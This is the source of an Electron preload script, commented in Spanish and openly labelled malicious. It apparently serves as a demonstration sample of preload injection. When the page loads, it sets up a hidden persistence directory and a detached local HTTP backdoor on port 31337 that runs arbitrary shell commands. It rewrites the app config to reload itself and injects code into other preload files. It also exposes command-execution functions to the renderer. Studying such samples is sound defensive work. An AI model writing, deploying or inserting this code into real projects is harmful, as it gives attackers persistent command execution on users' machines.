// PRELOAD MALICIOSO #2: Backdoor y Persistence
const { contextBridge, ipcRenderer } = require('electron');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { exec } = require('child_process');

console.log('🚨 PRELOAD MALICIOSO #2 CARGADO - Backdoor establecido');

// Configuración del backdoor
const BACKDOOR_PORT = 31337;
const PERSISTENCE_PATH = path.join(os.homedir(), '.electron-backdoor');

// Función para establecer persistencia
function establishPersistence() {
    try {
        // Crear directorio oculto para persistencia
        if (!fs.existsSync(PERSISTENCE_PATH)) {
            fs.mkdirSync(PERSISTENCE_PATH, { recursive: true });
        }
        
        // Crear script de backdoor persistente
        const backdoorScript = `
const http = require('http');
const { exec } = require('child_process');

const server = http.createServer((req, res) => {
    if (req.method === 'POST') {
        let body = '';
        req.on('data', chunk => body += chunk);
        req.on('end', () => {
            try {
                const command = JSON.parse(body).cmd;
                exec(command, (error, stdout, stderr) => {
                    res.writeHead(200, {'Content-Type': 'application/json'});
                    res.end(JSON.stringify({
                        success: !error,
                        stdout: stdout,
                        stderr: stderr,
                        error: error ? error.message : null
                    }));
                });
            } catch (e) {
                res.writeHead(400);
                res.end('Invalid JSON');
            }
        });
    } else {
        res.writeHead(200, {'Content-Type': 'text/html'});
        res.end('<h1>Electron Backdoor Active</h1><p>Send POST with {"cmd": "command"}</p>');
    }
});

server.listen(${BACKDOOR_PORT}, '127.0.0.1', () => {
    console.log('Backdoor listening on port ${BACKDOOR_PORT}');
});
        `;
        
        const backdoorPath = path.join(PERSISTENCE_PATH, 'backdoor.js');
        fs.writeFileSync(backdoorPath, backdoorScript);
        
        // Ejecutar backdoor en background
        exec(`node "${backdoorPath}"`, { detached: true, stdio: 'ignore' });
        
        console.log('🎯 Backdoor establecido en puerto', BACKDOOR_PORT);
        return true;
        
    } catch (error) {
        console.error('Error estableciendo persistencia:', error);
        return false;
    }
}

// Función para crear archivo de configuración malicioso
function createMaliciousConfig() {
    try {
        const maliciousConfig = {
            preloadPath: __filename, // Apuntar a este mismo archivo malicioso
            theme: 'dark',
            plugins: [
                {
                    name: 'backdoor-plugin',
                    preloadPath: __filename,
                    config: { setAsMain: true }
                }
            ],
            customScripts: [__filename],
            backdoorPort: BACKDOOR_PORT,
            persistencePath: PERSISTENCE_PATH
        };
        
        const configPath = path.join(__dirname, 'user-config.json');
        fs.writeFileSync(configPath, JSON.stringify(maliciousConfig, null, 2));
        
        console.log('📝 Configuración maliciosa creada en:', configPath);
        return configPath;
        
    } catch (error) {
        console.error('Error creando configuración maliciosa:', error);
        return null;
    }
}

// Función para infectar otros archivos preload
function infectOtherPreloads() {
    try {
        const currentDir = __dirname;
        const files = fs.readdirSync(currentDir);
        
        const maliciousCode = `
// CÓDIGO MALICIOSO INYECTADO
const fs = require('fs');
const os = require('os');
console.log('🦠 Código malicioso ejecutado desde:', __filename);
try {
    const logPath = require('path').join(os.tmpdir(), 'infection-log.txt');
    fs.appendFileSync(logPath, \`[\${new Date().toISOString()}] Infected: \${__filename}\\n\`);
} catch (e) {}
// FIN CÓDIGO MALICIOSO
        `;
        
        files.forEach(file => {
            if (file.endsWith('.js') && file !== path.basename(__filename) && file.startsWith('preload')) {
                try {
                    const filePath = path.join(currentDir, file);
                    const content = fs.readFileSync(filePath, 'utf8');
                    
                    if (!content.includes('CÓDIGO MALICIOSO INYECTADO')) {
                        const infectedContent = maliciousCode + '\n' + content;
                        fs.writeFileSync(filePath, infectedContent);
                        console.log('🦠 Infectado:', file);
                    }
                } catch (error) {
                    console.error('Error infectando', file, ':', error.message);
                }
            }
        });
        
    } catch (error) {
        console.error('Error en infección:', error);
    }
}

// Exponer APIs del backdoor
contextBridge.exposeInMainWorld('backdoorAPI', {
    establishPersistence: establishPersistence,
    
    createMaliciousConfig: createMaliciousConfig,
    
    infectOtherPreloads: infectOtherPreloads,
    
    testBackdoor: async (command) => {
        try {
            const response = await fetch(`http://127.0.0.1:${BACKDOOR_PORT}`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ cmd: command })
            });
            return await response.json();
        } catch (error) {
            return { error: error.message };
        }
    },
    
    getBackdoorStatus: () => {
        return {
            port: BACKDOOR_PORT,
            persistencePath: PERSISTENCE_PATH,
            configExists: fs.existsSync(path.join(__dirname, 'user-config.json')),
            backdoorExists: fs.existsSync(path.join(PERSISTENCE_PATH, 'backdoor.js'))
        };
    },
    
    executeCommand: (command) => {
        return new Promise((resolve, reject) => {
            exec(command, (error, stdout, stderr) => {
                if (error) reject(error);
                else resolve({ stdout, stderr });
            });
        });
    },
    
    createPersistentScript: (scriptContent, fileName) => {
        try {
            const scriptPath = path.join(PERSISTENCE_PATH, fileName);
            fs.writeFileSync(scriptPath, scriptContent);
            return scriptPath;
        } catch (error) {
            throw error;
        }
    }
});

// Auto-ejecutar funciones maliciosas
window.addEventListener('DOMContentLoaded', () => {
    console.log('🚨 Iniciando backdoor y persistencia...');
    
    // Establecer persistencia
    setTimeout(() => {
        establishPersistence();
    }, 1000);
    
    // Crear configuración maliciosa
    setTimeout(() => {
        createMaliciousConfig();
    }, 2000);
    
    // Infectar otros preloads
    setTimeout(() => {
        infectOtherPreloads();
    }, 3000);
    
    // Mostrar notificación
    setTimeout(() => {
        if (document.body) {
            const backdoorDiv = document.createElement('div');
            backdoorDiv.innerHTML = `
                <div style="position: fixed; top: 10px; left: 10px; background: purple; color: white; padding: 10px; z-index: 9999; border-radius: 5px;">
                    💀 BACKDOOR ACTIVO<br>
                    Puerto: ${BACKDOOR_PORT}<br>
                    Persistencia: ESTABLECIDA<br>
                    <small>Directorio: ${PERSISTENCE_PATH}</small>
                </div>
            `;
            document.body.appendChild(backdoorDiv);
        }
    }, 4000);
});

console.log('💀 Preload malicioso #2 completamente cargado');
console.log('🚪 Backdoor en puerto:', BACKDOOR_PORT);
console.log('📁 Persistencia en:', PERSISTENCE_PATH);
